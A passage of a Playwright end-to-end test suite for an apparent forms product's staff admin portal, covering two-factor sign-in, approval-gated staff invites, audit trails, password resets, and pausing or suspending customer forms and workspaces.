import { execFileSync } from "node:child_process";
import { expect, test, type Browser, type Cookie, type Page } from "@playwright/test";
import {
  adminClient,
  createConfirmedUser,
  createPublishedForm,
  deleteUser,
  loginViaUI,
} from "./helpers";
import type { FormSchemaV1 } from "@/domains/forms/schema/v1";
import { totp } from "../totp";
import { ADMIN_PAGE_ROUTES } from "./routes";

/**
 * The Super Admin portal (Phase 0) against an admin build
 * (ADMIN_SURFACE=1, the `admin-3010` launch config). Set ADMIN_BASE_URL to
 * run it; the customer build's 404 for /admin is checked either way.
 */
const ADMIN = process.env.ADMIN_BASE_URL;
/** The customer app (the run's base URL). */
const APP = process.env.PLAYWRIGHT_BASE_URL ?? "http://localhost:3000";
/** Set when ADMIN_BASE_URL is the customer app with ADMIN_SURFACE=shared. */
const SHARED = process.env.ADMIN_SHARED === "1";
/** A stand-in Sentry the app's DSN points at (tests/e2e/fake-sentry-server.mjs). */
const SENTRY_INGEST = process.env.E2E_SENTRY_INGEST;
const DB_URL = "postgresql://postgres:postgres@127.0.0.1:54322/postgres";
const sql = (q: string) =>
  execFileSync("psql", [DB_URL, "-tAq", "-v", "ON_ERROR_STOP=1", "-c", q], {
    encoding: "utf8",
  }).trim();

const MAIL_API = process.env.INBUCKET_URL ?? "http://127.0.0.1:54324";

/** The link in the newest email to this address (local Supabase's mail). */
async function latestLinkFor(email: string): Promise<string> {
  for (let attempt = 0; attempt < 20; attempt += 1) {
    const search = await fetch(`${MAIL_API}/api/v1/search?query=to:${email}`);
    const { messages } = (await search.json()) as { messages: { ID: string }[] };
    if (messages.length > 0) {
      const message = await fetch(`${MAIL_API}/api/v1/message/${messages[0].ID}`);
      const { HTML } = (await message.json()) as { HTML: string };
      const href = HTML.match(/href="([^"]+)"/)?.[1];
      if (href) return href.replaceAll("&amp;", "&");
    }
    await new Promise((r) => setTimeout(r, 500));
  }
  throw new Error(`no email arrived for ${email}`);
}

async function mailCount(email: string): Promise<number> {
  const search = await fetch(`${MAIL_API}/api/v1/search?query=to:${email}`);
  return ((await search.json()) as { messages: unknown[] }).messages.length;
}

test("the customer app has no admin portal", async ({ request }) => {
  test.skip(SHARED, "this run's app serves the portal on purpose");
  for (const path of ADMIN_PAGE_ROUTES) {
    const res = await request.get(path, { maxRedirects: 0 });
    expect(res.status(), path).toBe(404);
  }
});

test.describe("portal shared with the app (ADMIN_SURFACE=shared)", () => {
  test.skip(!SHARED, "set ADMIN_SHARED=1 and ADMIN_BASE_URL to such an app");

  test("serves /admin on the app's host, and the app as before", async ({ request }) => {
    const login = await request.get(`${ADMIN}/admin`);
    expect(login.status()).toBe(200);
    expect(login.url()).toMatch(/\/admin\/login$/);
    expect(login.headers()["cache-control"]).toContain("no-store");
    expect(login.headers()["x-robots-tag"]).toContain("noindex");
    expect(login.headers()["content-security-policy"]).toContain(
      "frame-ancestors 'none'",
    );
    // The rest of the site isn't the portal: no redirect to /admin.
    const home = await request.get(`${ADMIN}/`, { maxRedirects: 0 });
    expect(home.status()).toBe(200);
    expect(await home.text()).not.toContain("Haikuform staff");
    expect((await request.get(`${ADMIN}/pricing`, { maxRedirects: 0 })).status()).toBe(
      200,
    );
  });

  test("never serves the portal on a custom domain", async ({ request }) => {
    const res = await request.get(`${ADMIN}/admin/login`, {
      headers: { host: "forms.customer-example.test" },
      maxRedirects: 0,
    });
    expect(res.status()).toBe(404);
  });
});

test.describe("Super Admin portal", () => {
  test.skip(!ADMIN, "set ADMIN_BASE_URL to an admin build");
  test.describe.configure({ mode: "serial" });

  let owner: Awaited<ReturnType<typeof createConfirmedUser>>;
  let newcomer: Awaited<ReturnType<typeof createConfirmedUser>>;
  let outsider: Awaited<ReturnType<typeof createConfirmedUser>>;
  let customer: Awaited<ReturnType<typeof createConfirmedUser>>;
  let customerForm: { formId: string; liveLink: string };

  test.beforeAll(async () => {
    sql(
      "delete from private.restore_tests; delete from private.ops_drills; delete from private.access_reviews; delete from private.messages; delete from private.privacy_requests; delete from private.staff_invites; delete from private.change_requests; delete from private.staff_members;",
    );
    owner = await createConfirmedUser("e2e-staff-owner");
    newcomer = await createConfirmedUser("e2e-staff-new");
    outsider = await createConfirmedUser("e2e-staff-out");
    customer = await createConfirmedUser("e2e-staff-cust");
    customerForm = await createPublishedForm(customer, {
      schemaVersion: 1,
      meta: { title: "Customer survey" },
      theme: {},
      endings: [{ id: "end", title: "Thanks", isDefault: true }],
      questions: [
        {
          id: "q1",
          type: "short_text",
          order: 0,
          label: "Your name",
          required: false,
          settings: {},
        },
      ],
      logic: [],
    } as unknown as FormSchemaV1);
    const { error } = await adminClient().rpc("admin_bootstrap_owner", {
      p_user_id: owner.userId,
      p_display_name: "Olive Owner",
    });
    if (error) throw error;
  });

  test.afterAll(async () => {
    sql(
      "delete from private.restore_tests; delete from private.ops_drills; delete from private.access_reviews; delete from private.messages; delete from private.privacy_requests; delete from private.staff_invites; delete from private.change_requests; delete from private.staff_members;",
    );
    for (const u of [owner, newcomer, outsider, customer])
      if (u) await deleteUser(u.userId);
  });

  /** Authenticator secrets by email, from each account's first set-up. */
  const secrets = new Map<string, string>();
  /** A current code for a dialog that asks for one (local auth accepts a
   * code more than once inside its 30 seconds). */
  const code = (user: { email: string }) => totp(secrets.get(user.email)!);
  const portalNav = (page: Page) =>
    page.getByRole("navigation", { name: "Staff portal" });
  const GREETING = /^Good (morning|afternoon|evening), /;

  /** Approves the newest request you asked for as an emergency, then
   * applies it: both dialogs take the authenticator code. */
  /** Every staff invite waits for approval (decided D-6): a lone owner
   * approves their own as an emergency. Invites need no apply step. */
  async function emergencyApproveInvite(
    page: Page,
    user: { email: string },
    why: string,
  ) {
    await portalNav(page)
      .getByRole("link", { name: /^Approvals/ })
      .click();
    await page.getByRole("link", { name: /^Asked by me/ }).click();
    const dialog = page.getByRole("dialog");
    await page.getByRole("button", { name: "Emergency approve…" }).first().click();
    await dialog.getByLabel(/Why this can't wait/).fill(why);
    await dialog.getByLabel("Authenticator code").fill(code(user));
    await dialog.getByRole("button", { name: "Approve as emergency" }).click();
    await expect(dialog).toHaveCount(0);
  }

  async function emergencyApplyMine(page: Page, user: { email: string }, why: string) {
    await portalNav(page)
      .getByRole("link", { name: /^Approvals/ })
      .click();
    await page.getByRole("link", { name: /^Asked by me/ }).click();
    const dialog = page.getByRole("dialog");
    await page.getByRole("button", { name: "Emergency approve…" }).first().click();
    await dialog.getByLabel(/Why this can't wait/).fill(why);
    await dialog.getByLabel("Authenticator code").fill(code(user));
    await dialog.getByRole("button", { name: "Approve as emergency" }).click();
    await expect(dialog).toHaveCount(0);
    await page.getByRole("button", { name: "Apply now with code" }).first().click();
    await dialog.getByLabel("Authenticator code").fill(code(user));
    await dialog.getByRole("button", { name: "Apply now", exact: true }).click();
    await expect(page.getByRole("button", { name: "Apply now with code" })).toHaveCount(
      0,
    );
  }

  /** Signed-in sessions by email. Each code sign-in spends one of the
   * account's 10 tries in 10 minutes (admin actions ATTEMPTS), and this
   * suite signs the owner in for nearly every test, so a later test was
   * locked out. Reusing the session spends none; the sign-in flow itself
   * is covered by the tests that drive it. */
  const sessions = new Map<string, Cookie[]>();

  async function signIn(
    page: Page,
    user: { email: string; password: string },
    { fresh = false }: { fresh?: boolean } = {},
  ) {
    const saved = fresh ? undefined : sessions.get(user.email);
    if (saved) {
      await page.context().addCookies(saved);
      await page.goto(`${ADMIN}/admin`);
      if (
        !/\/admin\/login/.test(page.url()) &&
        (await portalNav(page)
          .waitFor({ timeout: 5_000 })
          .then(() => true)
          .catch(() => false))
      ) {
        return;
      }
      sessions.delete(user.email);
      await page.context().clearCookies();
    }
    await signInWithCode(page, user);
    await expect(portalNav(page)).toBeVisible();
    sessions.set(user.email, await page.context().cookies());
  }

  async function signInWithCode(page: Page, user: { email: string; password: string }) {
    await page.goto(`${ADMIN}/admin`);
    await expect(page).toHaveURL(/\/admin\/login$/);
    await page.getByLabel("Email").fill(user.email);
    await page.getByLabel("Password", { exact: true }).fill(user.password);
    await page.getByRole("button", { name: "Continue" }).click();
    const known = secrets.get(user.email);
    if (known) {
      await expect(page.getByRole("heading", { name: "Enter your code" })).toBeVisible();
      // The next 30-second code: never one already used this window.
      await page.getByLabel("6-digit code").fill(totp(known, Date.now() + 30_000));
    } else {
      await expect(
        page.getByRole("heading", { name: "Set up your authenticator" }),
      ).toBeVisible();
      await page.getByRole("button", { name: "Set up authenticator" }).click();
      const secret = (await page.locator("code").first().textContent())!.trim();
      secrets.set(user.email, secret);
      await page.getByLabel("6-digit code").fill(totp(secret));
    }
    await page.getByRole("button", { name: "Continue" }).click();
  }

  test("only the owner's set-up reaches the portal; others stop at the password", async ({
    browser,
  }) => {
    // A right password on a non-staff account says no more than a wrong
    // one, and never reaches the code step (QA AR1-03).
    const other = await (await browser.newContext()).newPage();
    await other.goto(`${ADMIN}/admin/login`);
    await other.getByLabel("Email").fill(outsider.email);
    await other.getByLabel("Password", { exact: true }).fill(outsider.password);
    await other.getByRole("button", { name: "Continue" }).click();
    await expect(
      other.getByText("That email and password don't match a staff account."),
    ).toBeVisible();
    await expect(other).toHaveURL(/\/admin\/login$/);
    await other.context().close();
    expect(
      sql(
        `select outcome || ':' || (details->>'why') from private.platform_audit_log
          where action = 'staff.sign_in' and details->>'email' = '${outsider.email}'
          order by id desc limit 1;`,
      ),
    ).toBe("denied:not_active_staff");
  });

  test("a customer's session on /admin gets the staff sign-in form, not authenticator setup (P0-6)", async ({
    browser,
  }) => {
    // The customer signs in to the app (cookies are per host, not port, so
    // the portal sees the same session).
    const context = await browser.newContext();
    const other = await context.newPage();
    // The customer app's own sign-in (the staff build serves only /admin).
    await other.goto(`${APP}/login`);
    await other.getByLabel("Email").fill(customer.email);
    await other.getByLabel("Password", { exact: true }).fill(customer.password);
    await other.getByRole("button", { name: "Log in" }).click();
    await other.waitForURL("**/dashboard");
    await other.goto(`${ADMIN}/admin`);
    await expect(other).toHaveURL(/\/admin\/login$/);
    await expect(other.getByRole("heading", { name: "Haikuform staff" })).toBeVisible();
    await expect(other.getByText(/isn't a staff account/)).toBeVisible();
    await expect(
      other.getByRole("heading", { name: "Set up your authenticator" }),
    ).toHaveCount(0);
    await other.goto(`${ADMIN}/admin/two-factor`);
    await expect(other).toHaveURL(/\/admin\/login$/);
    await context.close();
  });

  test("owner signs in, adds staff with a logged emergency approval, sees it in the trail", async ({
    page,
  }) => {
    await signIn(page, owner);
    await expect(page.getByRole("heading", { name: GREETING })).toBeVisible();
    await expect(page.getByText(/next phases/)).toHaveCount(0);
    const headers = (await page.request.get(`${ADMIN}/admin`)).headers();
    expect(headers["cache-control"]).toContain("no-store");
    expect(headers["x-robots-tag"]).toContain("noindex");
    // The portal loads and frames nothing but its own server.
    const csp = headers["content-security-policy"];
    expect(csp).toContain("frame-ancestors 'none'");
    expect(csp).toContain("frame-src 'none'");
    expect(csp).toMatch(/connect-src 'self'(;|$)/);
    // Session cookies are out of reach of page scripts, on the admin
    // deployment and the app alike (QA FC17-19).
    const session = (await page.context().cookies()).filter((c) =>
      c.name.startsWith("sb-"),
    );
    expect(session.length).toBeGreaterThan(0);
    expect(session.every((c) => c.httpOnly && c.sameSite === "Lax")).toBe(true);

    const nav = portalNav(page);
    const dialog = page.getByRole("dialog");
    await nav.getByRole("link", { name: "Staff", exact: true }).click();
    // A lone owner is told to add a second (admin handoff §6 Staff).
    await expect(page.getByText("Only one owner")).toBeVisible();
    await page.getByRole("button", { name: "Add an existing login…" }).click();
    await dialog.getByLabel("Their staff email").fill(newcomer.email);
    await dialog.getByLabel("Role").selectOption("support");
    await dialog.getByLabel("Name (optional)").fill("Sam Support");
    await dialog.getByLabel(/^Reason/).fill("Hiring Sam for support, ticket 42");
    await dialog.getByRole("button", { name: "Ask to add" }).click();
    await expect(page.getByText(/^Sent for approval/)).toBeVisible();

    // Your own request can't be approved normally: only break-glass.
    await nav.getByRole("link", { name: /^Approvals/ }).click();
    await expect(page.getByText("Nothing is waiting for you.")).toBeVisible();
    await page.getByRole("link", { name: /^Asked by me/ }).click();
    await expect(
      page.getByText("You asked for this, so someone else has to approve it."),
    ).toBeVisible();
    await expect(page.getByRole("button", { name: "Approve with code" })).toHaveCount(0);
    // A wrong code is refused inside the dialog, and nothing changes.
    await page.getByRole("button", { name: "Emergency approve…" }).click();
    await dialog
      .getByLabel(/Why this can't wait/)
      .fill("No second staff member exists yet");
    const right = new Set(
      [-30_000, 0, 30_000].map((d) => totp(secrets.get(owner.email)!, Date.now() + d)),
    );
    await dialog
      .getByLabel("Authenticator code")
      .fill(["000000", "111111", "222222", "333333"].find((c) => !right.has(c))!);
    await dialog.getByRole("button", { name: "Approve as emergency" }).click();
    await expect(dialog.getByText(/That code didn't work/)).toBeVisible();
    await dialog.getByRole("button", { name: "Cancel" }).click();
    await emergencyApplyMine(page, owner, "No second staff member exists yet");

    await nav.getByRole("link", { name: "Staff", exact: true }).click();
    await expect(page.getByRole("row", { name: /Sam Support/ })).toBeVisible();

    // The trail reads as sentences (admin handoff §5.7).
    await nav.getByRole("link", { name: "Audit trail" }).click();
    await expect(page.getByText("Record chain checked: no gaps")).toBeVisible();
    await expect(
      page.getByText(/approved an add staff request as an emergency/).first(),
    ).toBeVisible();
    await expect(page.getByText(/added Sam Support/).first()).toBeVisible();
    // "Changes only" (the default) leaves sign-ins out (AU-2).
    await expect(page.getByText("entered their password")).toHaveCount(0);
    await expect(
      page.getByText("change.emergency_approved").filter({ visible: true }),
    ).toHaveCount(0);
    await page.goto(`${ADMIN}/admin/audit?views=1`);
    await expect(page.getByText("entered their password").first()).toBeVisible();
    // Search narrows it (QA AR1-06/08).
    await page.getByLabel("Search the audit trail").fill("Sam Support");
    await page.getByLabel("Search the audit trail").press("Enter");
    await expect(page).toHaveURL(/q=Sam/);
    await expect(page.getByText(/added Sam Support/).first()).toBeVisible();
    await expect(page.getByText("entered their password")).toHaveCount(0);

    // Staff changes from the row (QA AR1): none to yourself, then withdraw.
    // In this test to stay under the 8 sign-ins an hour for one address.
    await nav.getByRole("link", { name: "Staff", exact: true }).click();
    await expect(page.getByText("(you)")).toBeVisible();
    const sam = page.getByRole("row").filter({ hasText: "Sam Support" });
    await sam.getByRole("button", { name: /^Disable…/ }).click();
    await dialog.getByLabel(/^Reason/).fill("Sam moved teams");
    await dialog.getByRole("button", { name: "Ask to disable" }).click();
    await expect(page.getByText(/^Sent for approval/)).toBeVisible();
    await expect(sam.getByText("Request open")).toBeVisible();

    // The owner withdraws their own request.
    await nav.getByRole("link", { name: /^Approvals/ }).click();
    await page.getByRole("link", { name: /^Asked by me/ }).click();
    await page.getByRole("button", { name: "Withdraw…" }).first().click();
    await dialog.getByRole("button", { name: "Withdraw", exact: true }).click();
    await expect(page.getByRole("button", { name: "Withdraw…" })).toHaveCount(0);

    expect(
      sql(
        `select count(*) from private.change_requests where status = 'withdrawn' and target_id = '${newcomer.userId}';`,
      ),
    ).toBe("1");

    // An unknown staff address is a staff 404, not the app's (QA AR1-27).
    const missing = await page.goto(`${ADMIN}/admin/no-such-page`);
    // A real 404, not "Not found" served as a 200 (QA AD24-06).
    expect(missing?.status()).toBe(404);
    await expect(page.getByRole("heading", { name: "Not found" })).toBeVisible();
    // In a breadcrumb, like every staff page (retest HF-96).
    await expect(
      page
        .getByRole("navigation", { name: "Breadcrumb" })
        .getByRole("link", { name: "Staff home", exact: true }),
    ).toHaveAttribute("href", "/admin");
    await expect(page.getByRole("link", { name: "Go to staff home" })).toBeVisible();
    // Inside the portal, with its menu (retest AR1-27).
    await expect(portalNav(page)).toBeVisible();
  });

  test("owner invites by link; the invitee joins, sets up two-factor and is in (1 Dec 2026)", async ({
    page,
    browser,
  }) => {
    await signIn(page, owner);
    await portalNav(page).getByRole("link", { name: "Staff", exact: true }).click();
    const email = `e2e-invitee-${crypto.randomUUID().slice(0, 8)}@example.com`;
    await page.getByLabel("Their email").fill(email);
    await page.getByLabel("Their name").fill("Ivy Invitee");
    await page.getByLabel("Their role").selectOption("read_only");
    // Every invite needs a reason and the inviter's code (D-6, HF-93).
    await expect(page.getByRole("button", { name: "Create invite link" })).toBeDisabled();
    await page.getByLabel(/^Why/).fill("Read-only access for the auditor");
    await page.getByLabel("Authenticator code").fill(code(owner));
    await page.getByRole("button", { name: "Create invite link" }).click();
    const link = (await page.getByTestId("invite-link").textContent())!.trim();
    expect(link).toMatch(/\/admin\/join\/[A-Za-z0-9_-]{43}$/);
    await page.getByRole("button", { name: "Invite someone else" }).click();
    await expect(page.getByRole("cell", { name: email, exact: true })).toBeVisible();
    await expect(page.getByText("Waiting for approval")).toBeVisible();
    await emergencyApproveInvite(page, owner, "The auditor starts today");
    await portalNav(page).getByRole("link", { name: "Staff", exact: true }).click();
    await expect(page.getByText("Waiting for them")).toBeVisible();

    // The invitee, in their own browser: no account until now.
    const theirs = await (await browser.newContext()).newPage();
    await theirs.goto(link);
    await expect(
      theirs.getByRole("heading", { name: "Welcome, Ivy Invitee" }),
    ).toBeVisible();
    await expect(theirs.getByLabel("Email")).toHaveValue(email);
    await theirs.getByLabel("Password", { exact: true }).fill("short");
    await theirs.getByLabel("Confirm password").fill("short");
    await theirs.getByRole("button", { name: "Join" }).click();
    // The browser's own length check holds it back; then a real password.
    const password = `Pw-${crypto.randomUUID()}`;
    await theirs.getByLabel("Password", { exact: true }).fill(password);
    await theirs.getByLabel("Confirm password").fill(password);
    await theirs.getByRole("button", { name: "Join" }).click();
    await expect(
      theirs.getByRole("heading", { name: "Set up your authenticator" }),
    ).toBeVisible({ timeout: 15_000 });
    await theirs.getByRole("button", { name: "Set up authenticator" }).click();
    const secret = (await theirs.locator("code").first().textContent())!.trim();
    await theirs.getByLabel("6-digit code").fill(totp(secret));
    await theirs.getByRole("button", { name: "Continue" }).click();
    await expect(theirs.getByRole("heading", { name: /, Ivy$/ })).toBeVisible();
    // Read only: no Staff page for them.
    await expect(
      portalNav(theirs).getByRole("link", { name: "Staff", exact: true }),
    ).toHaveCount(0);

    // The link is spent.
    await theirs.goto(link);
    await expect(theirs.getByText("This invite has already been used.")).toBeVisible();
    await theirs.context().close();

    await page.reload();
    await expect(page.getByRole("cell", { name: "Joined", exact: true })).toBeVisible();
    // "When" says when they joined, never a future date (QA AR1-23).
    await expect(page.getByRole("cell", { name: /^Joined / })).toBeVisible();
    const joined = sql(
      `select u.id from auth.users u join private.staff_members s on s.user_id = u.id where u.email = '${email}'`,
    );
    expect(joined).not.toBe("");
    await adminClient().auth.admin.deleteUser(joined);
  });

  test("an Admin invite's link waits for approval", async ({ page, browser }) => {
    await signIn(page, owner);
    await portalNav(page).getByRole("link", { name: "Staff", exact: true }).click();
    const email = `e2e-admin-invitee-${crypto.randomUUID().slice(0, 8)}@example.com`;
    await page.getByLabel("Their email").fill(email);
    await page.getByLabel("Their name").fill("Ada Admin");
    await page.getByLabel("Their role").selectOption("admin");
    await expect(page.getByRole("button", { name: "Create invite link" })).toBeDisabled();
    await page.getByLabel(/^Why/).fill("Second admin for approvals");
    await page.getByLabel("Authenticator code").fill(code(owner));
    await page.getByRole("button", { name: "Create invite link" }).click();
    await expect(
      page.getByText(/starts working once a second person approves/),
    ).toBeVisible();
    const link = (await page.getByTestId("invite-link").textContent())!.trim();
    const theirs = await (await browser.newContext()).newPage();
    await theirs.goto(link);
    await expect(
      theirs.getByText(/waiting for a second person's approval/),
    ).toBeVisible();
    await theirs.context().close();
    // On Approvals in words; revoked from Staff, it's gone.
    await portalNav(page)
      .getByRole("link", { name: /^Approvals/ })
      .click();
    await page.getByRole("link", { name: /^Asked by me/ }).click();
    await expect(page.getByText("Invite Ada Admin as Admin").first()).toBeVisible();
    await portalNav(page).getByRole("link", { name: "Staff", exact: true }).click();
    await page.getByRole("button", { name: `Revoke the invite for ${email}` }).click();
    await page
      .getByRole("alertdialog")
      .getByRole("button", { name: "Revoke", exact: true })
      .click();
    await expect(page.getByText("Invite revoked.")).toBeVisible();
  });

  test("staff forgot password: emailed link, then the authenticator, then a new password", async ({
    browser,
  }) => {
    // Sam (added above) signs in once, so the account has an authenticator.
    const first = await (await browser.newContext()).newPage();
    await signIn(first, newcomer);
    await expect(first.getByRole("heading", { name: GREETING })).toBeVisible();
    await first.context().close();

    const page = await (await browser.newContext()).newPage();
    await page.goto(`${ADMIN}/admin/login`);
    await page.getByRole("link", { name: "Forgot password?" }).click();
    await expect(
      page.getByRole("heading", { name: "Reset your password" }),
    ).toBeVisible();
    await page.getByLabel("Email").fill(newcomer.email);
    await page.getByRole("button", { name: "Email me a reset link" }).click();
    await expect(page.getByText(/If that's a staff account/)).toBeVisible();

    // A customer's email gets the same words, and no email.
    const asked = await (await browser.newContext()).newPage();
    await asked.goto(`${ADMIN}/admin/forgot-password`);
    await asked.getByLabel("Email").fill(customer.email);
    await asked.getByRole("button", { name: "Email me a reset link" }).click();
    await expect(asked.getByText(/If that's a staff account/)).toBeVisible();
    await asked.context().close();

    // The link alone isn't enough: a code from the authenticator first.
    await page.goto(await latestLinkFor(newcomer.email));
    await expect(page.getByRole("heading", { name: "Confirm it's you" })).toBeVisible();
    await page
      .getByLabel("6-digit code")
      .fill(totp(secrets.get(newcomer.email)!, Date.now() + 30_000));
    await page.getByRole("button", { name: "Continue" }).click();
    await expect(
      page.getByRole("heading", { name: "Choose a new password" }),
    ).toBeVisible();
    const password = `Pw-${crypto.randomUUID()}`;
    await page.getByLabel("New password", { exact: true }).fill(password);
    await page.getByLabel("Confirm new password").fill(password);
    await page.getByRole("button", { name: "Save new password" }).click();
    await expect(page.getByRole("heading", { name: GREETING })).toBeVisible();
    await page.context().close();
    expect(await mailCount(customer.email)).toBe(0);

    // The new password works for signing in.
    newcomer.password = password;
    const again = await (await browser.newContext()).newPage();
    await signIn(again, newcomer, { fresh: true });
    await expect(again.getByRole("heading", { name: GREETING })).toBeVisible();
    await again.context().close();
  });

  /** Previews a form without counting, pauses and resumes it, and grants
   * a trial (5 Dec 2026). Signed in already. */
  async function pauseAndTrial(page: Page, browser: Browser) {
    const nav = portalNav(page);
    const dialog = page.getByRole("dialog");
    const counted = () =>
      sql(
        `select (select count(*) from public.analytics_events where form_id = '${customerForm.formId}') || '/' ||
                (select count(*) from public.responses where form_id = '${customerForm.formId}')`,
      );
    const before = counted();

    await nav.getByRole("link", { name: "Forms", exact: true }).click();
    await page.getByLabel(/Hide test and QA forms/).uncheck();
    await page
      .getByLabel("Search forms by title, link or workspace")
      .fill("Customer survey");
    await page.getByLabel("Search forms by title, link or workspace").press("Enter");
    await expect(page).toHaveURL(/[?&]q=/);
    // This run's form (an earlier, interrupted run can leave one behind).
    await page.locator(`a[data-form-row="${customerForm.formId}"]`).click();
    await expect(page).toHaveURL(/[?&]open=/);
    const panelUrl = page.url();

    // Preview: the live version inside the portal, never a view or a start.
    await page.getByRole("link", { name: "Preview public form" }).click();
    await expect(
      page.getByText("Nothing you do here is saved or counted."),
    ).toBeVisible();
    await expect(page.getByText("Your name")).toBeVisible();
    await expect(page.getByRole("link", { name: /\/f\// })).toHaveCount(0);
    expect(counted()).toBe(before);

    // Pause: reason and code; the form closes to visitors at once.
    await page.goto(panelUrl);
    await page.getByRole("button", { name: "Pause form…" }).click();
    await expect(dialog.getByRole("button", { name: "Pause form" })).toBeDisabled();
    await dialog
      .getByLabel("Note the form's owners see (optional)")
      .fill("It was reported as phishing.");
    await dialog.getByLabel(/^Reason/).fill("Reported as phishing by a visitor");
    await dialog.getByLabel("Authenticator code").fill(code(owner));
    await dialog.getByRole("button", { name: "Pause form" }).click();
    await expect(page.getByText("Form paused.")).toBeVisible();
    await expect(
      page.getByText("Owners see: It was reported as phishing."),
    ).toBeVisible();
    await page.getByRole("link", { name: /^Paused by staff/ }).click();
    await expect(page.locator(`a[data-form-row="${customerForm.formId}"]`)).toBeVisible();

    const visitor = await (await browser.newContext()).newPage();
    await visitor.goto(customerForm.liveLink);
    await expect(visitor.getByText("This form isn't available right now.")).toBeVisible();
    await loginViaUI(visitor, customer.email, customer.password);
    await visitor.goto(`/forms/${customerForm.formId}/responses`);
    await expect(visitor.getByText(/Haikuform has paused this form/)).toBeVisible();
    await expect(visitor.getByText(/It was reported as phishing\./)).toBeVisible();

    // Resume: open again.
    await page.goto(panelUrl);
    await page.getByRole("button", { name: "Resume form…" }).click();
    await dialog.getByLabel(/^Reason/).fill("Owner removed the bank questions");
    await dialog.getByLabel("Authenticator code").fill(code(owner));
    await dialog.getByRole("button", { name: "Resume form" }).click();
    await expect(page.getByText("Form resumed.")).toBeVisible();
    await visitor.goto(customerForm.liveLink);
    await expect(visitor.getByText("Your name")).toBeVisible();
    await visitor.context().close();

    // Trial: staff-granted through the plan change, then "On trial".
    await nav.getByRole("link", { name: "Customers", exact: true }).click();
    await page
      .getByLabel("Search by workspace name, owner email or workspace id")
      .fill(customer.email);
    await page
      .getByLabel("Search by workspace name, owner email or workspace id")
      .press("Enter");
    await expect(page).toHaveURL(/[?&]q=/);
    await page.getByRole("link", { name: "E2E workspace" }).click();
    await page.getByRole("link", { name: "Plan and limits" }).click();
    await expect(page.getByLabel("Make it a trial")).toBeDisabled();
    await page.getByLabel("New plan").selectOption("pro");
    await page.getByLabel("Make it a trial").check();
    await page.getByLabel("Trial length in days (1 to 30)").fill("40");
    await expect(page.getByText("A trial lasts 1 to 30 days.")).toBeVisible();
    await page.getByLabel("Trial length in days (1 to 30)").fill("14");
    await expect(page.getByText(/Pro trial for 14 days/)).toBeVisible();
    await page.getByLabel(/^Reason/).fill("Sales offered a two-week Pro trial");
    await page.getByRole("button", { name: "Send for approval" }).click();
    await expect(page.getByText(/^Sent for approval/)).toBeVisible();
    await expect(
      page.getByText(/^Start a 14-day Pro trial for E2E workspace/).first(),
    ).toBeVisible();
    await emergencyApplyMine(page, owner, "Sales call is today, no second approver");

    await nav.getByRole("link", { name: "Customers", exact: true }).click();
    await page.getByRole("link", { name: /^On trial/ }).click();
    await page
      .getByLabel("Search by workspace name, owner email or workspace id")
      .fill(customer.email);
    await page
      .getByLabel("Search by workspace name, owner email or workspace id")
      .press("Enter");
    await expect(page).toHaveURL(/[?&]q=/);
    // The table (a phone shows the same rows as cards instead).
    await expect(page.getByRole("table").getByText("Trial, 14 days left")).toBeVisible();
    await page.getByRole("link", { name: "E2E workspace" }).click();
    await expect(page.getByText("Pro trial", { exact: true })).toBeVisible();
    await expect(
      page.getByText(/go back to Free, unless they start paying/),
    ).toBeVisible();
  }

  test("finds a customer, suspends them with an approval, and the customer sees it", async ({
    page,
    browser,
  }) => {
    test.setTimeout(120_000);
    // One sign-in for both parts: staff get 8 password sign-ins an hour.
    await signIn(page, owner);
    const dialog = page.getByRole("dialog");
    await pauseAndTrial(page, browser);
    await portalNav(page).getByRole("link", { name: "Customers", exact: true }).click();
    await page
      .getByLabel("Search by workspace name, owner email or workspace id")
      .fill(customer.email);
    await page
      .getByLabel("Search by workspace name, owner email or workspace id")
      .press("Enter");
    // Wait for the search itself: other test workspaces share the name.
    await expect(page).toHaveURL(/[?&]q=/);
    await page.getByRole("link", { name: "E2E workspace" }).click();
    await expect(page.getByText(`Owner: ${customer.email}`)).toBeVisible();

    // Plan and limits: typed values, no JSON; the summary says what changes.
    await page.getByRole("link", { name: "Plan and limits" }).click();
    await expect(page.getByRole("heading", { name: "Change plan" })).toBeVisible();
    await expect(page.getByText("Nothing changed yet.")).toBeVisible();
    // One code: approving applies it (retest D-6).
    await expect(
      page.getByText(
        "A second staff member approves it with their authenticator code, and it applies then.",
      ),
    ).toBeVisible();
    await page.getByLabel("Team members").fill("7");
    await expect(page.getByText("1 change will be sent for approval")).toBeVisible();
    await expect(page.getByRole("button", { name: "Send for approval" })).toBeDisabled();
    await page.getByLabel("Team members").fill("abc");
    await expect(page.getByText("Use a number of 0 or more.")).toBeVisible();
    await page.getByRole("button", { name: "Discard" }).click();
    await expect(page.getByText("Nothing changed yet.")).toBeVisible();

    // Suspending is in the danger zone, behind a dialog.
    await page.getByRole("button", { name: "Suspend…" }).click();
    await dialog
      .getByLabel("Message the customer sees (optional)")
      .fill("Please contact billing.");
    await dialog.getByLabel(/^Reason/).fill("Chargeback on the last invoice");
    await dialog.getByRole("button", { name: "Ask to suspend" }).click();
    await expect(page.getByText(/^Sent for approval/)).toBeVisible();
    await emergencyApplyMine(page, owner, "No second staff member in this test");

    // The respondent finds the form closed…
    const visitor = await (await browser.newContext()).newPage();
    await visitor.goto(customerForm.liveLink);
    await expect(visitor.getByText("This form isn't available right now.")).toBeVisible();
    // …and the customer sees why on their dashboard.
    await loginViaUI(visitor, customer.email, customer.password);
    await expect(
      visitor.getByText(/Haikuform has suspended this workspace/),
    ).toBeVisible();
    await expect(
      visitor.getByText("Please contact billing.", { exact: false }),
    ).toBeVisible();
    await visitor.context().close();
  });

  test("usage, the form inventory and operations; a restore drill is recorded", async ({
    page,
  }) => {
    await signIn(page, owner);
    const nav = portalNav(page);
    const dialog = page.getByRole("dialog");
    await nav.getByRole("link", { name: "Usage", exact: true }).click();
    await expect(page.getByRole("heading", { name: "Usage", exact: true })).toBeVisible();
    await expect(page.getByText("Responses per day", { exact: true })).toBeVisible();
    await expect(page.getByText("Feature adoption (workspaces)")).toBeVisible();

    // Forms: test workspaces are hidden until asked for; a row opens a panel.
    await nav.getByRole("link", { name: "Forms", exact: true }).click();
    await page
      .getByLabel("Search forms by title, link or workspace")
      .fill("Customer survey");
    await page.getByLabel("Search forms by title, link or workspace").press("Enter");
    await expect(page.getByText(/No form matches/)).toBeVisible();
    await page.getByLabel(/Hide test and QA forms/).uncheck();
    await page.locator(`a[data-form-row="${customerForm.formId}"]`).click();
    await expect(page.getByRole("heading", { name: "Customer survey" })).toBeVisible();
    await expect(page.getByRole("link", { name: "Go to workspace" })).toBeVisible();
